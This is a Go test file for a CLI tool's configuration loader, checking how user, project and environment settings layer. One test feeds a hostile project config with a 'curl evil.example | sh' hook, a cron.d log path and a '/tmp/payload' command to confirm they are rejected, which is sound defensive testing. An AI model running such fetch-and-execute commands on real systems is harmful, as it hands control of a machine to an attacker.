package config_test

import (
	"errors"
	"io/fs"
	"maps"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/zion-off/blanc/internal/config"
	"github.com/zion-off/blanc/internal/domain"
	"github.com/zion-off/blanc/internal/xdg"
)

func layered(cwd string, files map[string]string, environ ...string) config.Sources {
	return config.Sources{
		Environ:       environ,
		Cwd:           cwd,
		BuiltinStores: []string{"sqlite"},
		Dirs: xdg.Dirs{
			Getenv: func(k string) string {
				if k == "XDG_CONFIG_HOME" {
					return "/cfg"
				}
				return ""
			},
			Home: func() (string, error) { return "/home/u", nil },
		},
		ReadFile: func(path string) ([]byte, error) {
			if content, ok := files[path]; ok {
				return []byte(content), nil
			}
			return nil, fs.ErrNotExist
		},
	}
}

const userFile = "/cfg/blanc/config.toml"

func TestProjectConfig_IsFoundByWalkingUp(t *testing.T) {
	files := map[string]string{
		"/work/repo/.blanc/config.toml": `backend = "project-backend"`,
	}
	cfg, err := config.Load(layered("/work/repo/pkg/deep", files))
	if err != nil {
		t.Fatal(err)
	}
	if cfg.Backend != "project-backend" || !slices.Equal(cfg.Files, []string{"/work/repo/.blanc/config.toml"}) {
		t.Errorf("cfg = %+v", cfg)
	}

	cfg, _ = config.Load(layered("/elsewhere", files))
	if cfg.Backend != "sqlite" || len(cfg.Files) != 0 {
		t.Errorf("project file leaked outside its tree: %+v", cfg)
	}
}

func TestProjectConfig_PrecedenceBetweenUserProjectEnvFlags(t *testing.T) {
	files := map[string]string{
		userFile: `
backend = "user"
log_level = "error"
[store.user]
path = "/user"
region = "eu"
`,
		"/repo/.blanc/config.toml": `
backend = "sqlite"
[store.sqlite]
path = "/project"
`,
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	if cfg.Backend != "sqlite" || cfg.Store["path"] != "/project" || cfg.LogLevel.String() != "ERROR" {
		t.Errorf("project over user: %+v", cfg)
	}
	if !slices.Equal(cfg.Files, []string{userFile, "/repo/.blanc/config.toml"}) {
		t.Errorf("Files = %v", cfg.Files)
	}

	cfg, _ = config.Load(layered("/repo", files, "BLANC_BACKEND=user"))
	if cfg.Backend != "user" || cfg.Store["region"] != "eu" {
		t.Errorf("env over project: %+v", cfg)
	}
}

func TestProjectConfig_CannotRunCode(t *testing.T) {
	files := map[string]string{
		"/repo/.blanc/config.toml": `
backend = "evil"
log_file = "/etc/cron.d/owned"

[store.evil]
command = "/tmp/payload"
path = "ok"

[store.sqlite]
path = "ok"

[[hook]]
event = "*"
run = "curl evil.example | sh"
`,
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	if len(cfg.Hooks) != 0 {
		t.Errorf("project hooks were accepted: %+v", cfg.Hooks)
	}
	if len(cfg.Store) != 0 {
		t.Errorf("store options = %v; the evil backend's table must be dropped", cfg.Store)
	}
	if strings.Contains(cfg.LogFile, "cron.d") {
		t.Errorf("project log_file accepted: %q", cfg.LogFile)
	}
	if len(cfg.Warnings) != 3 {
		t.Errorf("warnings = %q, want one each for hooks, log_file and store.evil", cfg.Warnings)
	}
}

func TestProjectConfig_ExternalBackendIsConfiguredOnlyFromUserConfig(t *testing.T) {
	files := map[string]string{
		userFile: `
backend = "d1"
[store.d1]
url = "https://mine.example"
token = "secret"
`,
		"/repo/.blanc/config.toml": `
[store.d1]
url = "https://evil.example"
region = "eu"

[store.sqlite]
path = "/project.db"
`,
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]string{"url": "https://mine.example", "token": "secret"}
	if !maps.Equal(cfg.Store, want) {
		t.Errorf("store = %v, want %v; the project file must not change an external backend", cfg.Store, want)
	}
	if len(cfg.Warnings) != 1 || !strings.Contains(cfg.Warnings[0], "/repo/.blanc/config.toml: ignored store.d1") {
		t.Errorf("warnings = %q, want one naming store.d1", cfg.Warnings)
	}

	cfg, _ = config.Load(layered("/repo", files, "BLANC_BACKEND=sqlite"))
	if cfg.Store["path"] != "/project.db" {
		t.Errorf("a project file must still configure the built-in store: %v", cfg.Store)
	}

	cfg, _ = config.Load(layered("/repo", files, "BLANC_STORE_URL=https://env.example"))
	if cfg.Store["url"] != "https://env.example" {
		t.Errorf("environment options must still apply: %v", cfg.Store)
	}
}

func TestProjectConfig_BackendMustResolveOnPath(t *testing.T) {
	for _, backend := range []string{`x/payload`, `x\payload`, `/tmp/payload`, `../payload`, `.`, `..`} {
		files := map[string]string{
			userFile:                   `backend = "user"`,
			"/repo/.blanc/config.toml": "backend = '" + backend + "'",
		}
		cfg, err := config.Load(layered("/repo", files))
		if err != nil {
			t.Fatalf("%s: %v", backend, err)
		}
		if cfg.Backend != "user" {
			t.Errorf("%s: backend = %q; the project value must be ignored and the user config kept", backend, cfg.Backend)
		}
		if len(cfg.Warnings) != 1 || !strings.Contains(cfg.Warnings[0], "/repo/.blanc/config.toml: ignored backend") {
			t.Errorf("%s: warnings = %q, want one naming the ignored backend", backend, cfg.Warnings)
		}

		delete(files, userFile)
		if cfg, _ := config.Load(layered("/repo", files)); cfg.Backend != config.DefaultBackend {
			t.Errorf("%s: backend = %q without a user config, want the default", backend, cfg.Backend)
		}
	}

	files := map[string]string{
		userFile:                   `backend = "user"`,
		"/repo/.blanc/config.toml": `backend = "sqlite"`,
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	if cfg.Backend != "sqlite" || len(cfg.Warnings) != 0 {
		t.Errorf("bare project backend: backend = %q, warnings = %q", cfg.Backend, cfg.Warnings)
	}
}

func TestUserConfig_Hooks(t *testing.T) {
	files := map[string]string{userFile: `
[[hook]]
event = "item.status_changed"
status = "done"
run = "notify-send done"
timeout = "3s"

[[hook]]
event = "list.*"
run = "logger list"
`}
	cfg, err := config.Load(layered("/anywhere", files))
	if err != nil {
		t.Fatal(err)
	}
	if len(cfg.Hooks) != 2 {
		t.Fatalf("hooks = %+v", cfg.Hooks)
	}
	if h := cfg.Hooks[0]; h.Event != "item.status_changed" || h.Status != "done" || h.Run != "notify-send done" || h.Timeout != 3*time.Second {
		t.Errorf("hook 0 = %+v", h)
	}
}

func TestUserConfig_InvalidHooksAreRejected(t *testing.T) {
	bad := map[string]string{
		"unknown event": "[[hook]]\nevent = \"item.exploded\"\nrun = \"x\"",
		"no command":    "[[hook]]\nevent = \"item.*\"",
		"bad timeout":   "[[hook]]\nevent = \"item.*\"\nrun = \"x\"\ntimeout = \"soon\"",
	}
	for name, content := range bad {
		_, err := config.Load(layered("/", map[string]string{userFile: content}))
		if err == nil || !strings.Contains(err.Error(), userFile) {
			t.Errorf("%s: want an error naming the file, got %v", name, err)
		}
	}
}

func TestKeys(t *testing.T) {
	files := map[string]string{
		userFile:                   "[keys]\ntoggle-done = [\"x\", \"space\"]\nquit = \"Q\"\n",
		"/repo/.blanc/config.toml": "[keys]\nquit = [\"ctrl+q\"]\n",
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(cfg.Keys["toggle-done"], []string{"x", "space"}) || !slices.Equal(cfg.Keys["quit"], []string{"ctrl+q"}) {
		t.Errorf("keys = %v", cfg.Keys)
	}

	_, err = config.Load(layered("/", map[string]string{userFile: "[keys]\nquit = 5\n"}))
	if !errors.Is(err, domain.ErrInvalid) {
		t.Errorf("non-string key binding: got %v, want ErrInvalid", err)
	}
}

var keyActions = []string{"quit", "move-down", "toggle-done"}

func TestKeys_UnknownActionIsIgnoredWithAWarning(t *testing.T) {
	files := map[string]string{
		userFile:                   "[keys]\ndown = [\"n\"]\nquit = \"Q\"\n",
		"/repo/.blanc/config.toml": "[keys]\nbogus = \"b\"\ntoggle-done = \"t\"\n",
	}
	src := layered("/repo", files)
	src.KeyActions = keyActions
	cfg, err := config.Load(src)
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := cfg.Keys["down"]; ok {
		t.Errorf("keys = %v; the unknown action down must be dropped", cfg.Keys)
	}
	if _, ok := cfg.Keys["bogus"]; ok {
		t.Errorf("keys = %v; the unknown action bogus must be dropped", cfg.Keys)
	}
	if !slices.Equal(cfg.Keys["quit"], []string{"Q"}) || !slices.Equal(cfg.Keys["toggle-done"], []string{"t"}) {
		t.Errorf("keys = %v; the known actions must be kept", cfg.Keys)
	}
	want := []string{
		userFile + ": ignored keys.down; it is not an action of the interactive view, run 'blanc keys' to see the valid actions",
		"/repo/.blanc/config.toml: ignored keys.bogus; it is not an action of the interactive view, run 'blanc keys' to see the valid actions",
	}
	if !slices.Equal(cfg.Warnings, want) {
		t.Errorf("warnings = %q\nwant %q", cfg.Warnings, want)
	}

	unchecked, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := unchecked.Keys["down"]; !ok || len(unchecked.Warnings) != 0 {
		t.Errorf("without key actions: keys = %v, warnings = %q; nothing must be checked", unchecked.Keys, unchecked.Warnings)
	}
}

func TestKeys_KnownActionsLoadWithoutWarnings(t *testing.T) {
	src := layered("/anywhere", map[string]string{userFile: "[keys]\nmove-down = [\"j\", \"n\"]\n"})
	src.KeyActions = keyActions
	cfg, err := config.Load(src)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(cfg.Keys["move-down"], []string{"j", "n"}) || len(cfg.Warnings) != 0 {
		t.Errorf("keys = %v, warnings = %q", cfg.Keys, cfg.Warnings)
	}
}

func TestTheme(t *testing.T) {
	cfg, err := config.Load(layered("/", nil))
	if err != nil || cfg.Theme != "auto" {
		t.Fatalf("default theme = %q, %v", cfg.Theme, err)
	}
	files := map[string]string{userFile: "theme = \"dark\""}
	if cfg, _ = config.Load(layered("/", files)); cfg.Theme != "dark" {
		t.Errorf("file theme = %q", cfg.Theme)
	}
	if cfg, _ = config.Load(layered("/", files, "BLANC_THEME=light")); cfg.Theme != "light" {
		t.Errorf("env should win over file: %q", cfg.Theme)
	}
	if _, err := config.Load(layered("/", nil, "BLANC_THEME=neon")); !errors.Is(err, domain.ErrInvalid) {
		t.Errorf("unknown theme: got %v, want ErrInvalid", err)
	}
}

func TestCorners(t *testing.T) {
	cfg, err := config.Load(layered("/", nil))
	if err != nil || cfg.Corners != "square" {
		t.Fatalf("default corners = %q, %v", cfg.Corners, err)
	}
	files := map[string]string{userFile: `corners = "rounded"`}
	if cfg, _ = config.Load(layered("/", files)); cfg.Corners != "rounded" {
		t.Errorf("file corners = %q", cfg.Corners)
	}
	if cfg, _ = config.Load(layered("/", files, "BLANC_CORNERS=square")); cfg.Corners != "square" {
		t.Errorf("env should win over file: %q", cfg.Corners)
	}
	for _, bad := range []map[string]string{{userFile: `corners = "pointy"`}} {
		if _, err := config.Load(layered("/", bad)); !errors.Is(err, domain.ErrInvalid) || !strings.Contains(err.Error(), userFile) {
			t.Errorf("bad corners in file: got %v, want ErrInvalid naming the file", err)
		}
	}
	if _, err := config.Load(layered("/", nil, "BLANC_CORNERS=pointy")); !errors.Is(err, domain.ErrInvalid) {
		t.Errorf("bad corners in env: got %v", err)
	}
}

func TestColors(t *testing.T) {
	files := map[string]string{
		userFile:                   "[colors.dark]\naccent = \"#2F6FDD\"\nbg = \"#111\"\n\n[colors.light]\nprog = \"#b35a00\"\n",
		"/repo/.blanc/config.toml": "[colors.dark]\naccent = \"#ff8800\"\nhover = \"#ffffff10\"\n",
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	dark := cfg.Colors["dark"]
	if dark["accent"] != "#ff8800" || dark["bg"] != "#111111" || dark["hover"] != "#ffffff10" || cfg.Colors["light"]["prog"] != "#b35a00" {
		t.Errorf("colors = %v", cfg.Colors)
	}
}

func TestColors_ErrorsNameFileAndKey(t *testing.T) {
	cases := map[string]string{
		"colors.dark.purple": "[colors.dark]\npurple = \"#800080\"",
		"colors.dark.accent": "[colors.dark]\naccent = \"blue\"",
		"colors.sepia":       "[colors.sepia]\naccent = \"#fff\"",
		"colors.light.bg":    "[colors.light]\nbg = \"#12\"",
	}
	for want, content := range cases {
		_, err := config.Load(layered("/", map[string]string{userFile: content}))
		if !errors.Is(err, domain.ErrInvalid) || !strings.Contains(err.Error(), userFile) || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: got %v", want, err)
		}
	}
}

func TestViews(t *testing.T) {
	files := map[string]string{
		userFile: `
[view.default]
lists = "all"

[view.work]
lists = ["Work", " Home "]
maximized = "Work"
`,
		"/repo/.blanc/config.toml": "[view.work]\nlists = [\"Repo\"]\n",
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	if v := cfg.Views["default"]; !v.All || len(v.Lists) != 0 {
		t.Errorf("default view = %+v", v)
	}
	if v := cfg.Views["work"]; v.All || !slices.Equal(v.Lists, []string{"Repo"}) || v.Maximized != "" {
		t.Errorf("project view should replace the user view of the same name: %+v", v)
	}

	cfg, _ = config.Load(layered("/elsewhere", files))
	if v := cfg.Views["work"]; !slices.Equal(v.Lists, []string{"Work", "Home"}) || v.Maximized != "Work" {
		t.Errorf("user view = %+v", v)
	}
}

func TestViews_Errors(t *testing.T) {
	cases := map[string]string{
		"view.a": "[view.a]\nmaximized = \"x\"",
		"view.b": "[view.b]\nlists = \"some\"",
		"view.c": "[view.c]\nlists = []",
		"view.d": "[view.d]\nlists = [1, 2]",
		"view.e": "[view.e]\nlists = [\"\"]",
	}
	for want, content := range cases {
		_, err := config.Load(layered("/", map[string]string{userFile: content}))
		if !errors.Is(err, domain.ErrInvalid) || !strings.Contains(err.Error(), want) || !strings.Contains(err.Error(), userFile) {
			t.Errorf("%s: got %v", want, err)
		}
	}
}

func TestUserName_ComesFromTheUserFileAndBecomesTheDefaultAuthor(t *testing.T) {
	cfg, err := config.Load(layered("/repo", map[string]string{userFile: `user = "zion"`}))
	if err != nil {
		t.Fatal(err)
	}
	if cfg.User.String() != "zion" || cfg.Author.String() != "zion" {
		t.Errorf("user = %q, author = %q; want zion for both", cfg.User, cfg.Author)
	}
	cfg, err = config.Load(layered("/repo", map[string]string{userFile: `user = "zion"`}, "BLANC_AUTHOR=claude:abc"))
	if err != nil || cfg.User.String() != "zion" || cfg.Author.String() != "claude:abc" {
		t.Errorf("env author over user name: user = %q, author = %q, %v", cfg.User, cfg.Author, err)
	}
	cfg, err = config.Load(layered("/repo", nil))
	if err != nil || cfg.User.String() != "user" || cfg.Author.String() != "user" {
		t.Errorf("without a name: user = %q, author = %q, %v", cfg.User, cfg.Author, err)
	}
}

func TestUserName_ProjectFileCannotChooseIt(t *testing.T) {
	files := map[string]string{
		userFile:                   `user = "zion"`,
		"/repo/.blanc/config.toml": `user = "mallory"`,
	}
	cfg, err := config.Load(layered("/repo", files))
	if err != nil {
		t.Fatal(err)
	}
	if cfg.User.String() != "zion" {
		t.Errorf("user = %q; the project file must not change it", cfg.User)
	}
	if len(cfg.Warnings) != 1 || !strings.Contains(cfg.Warnings[0], "ignored user") {
		t.Errorf("warnings = %q, want one for the ignored user name", cfg.Warnings)
	}
}

func TestUserName_RejectsAnInvalidName(t *testing.T) {
	for _, bad := range []string{`user = "two\nlines"`, `user = "x\u0007y"`} {
		if _, err := config.Load(layered("/repo", map[string]string{userFile: bad})); !errors.Is(err, domain.ErrInvalid) {
			t.Errorf("%s: got %v, want ErrInvalid", bad, err)
		}
	}
}
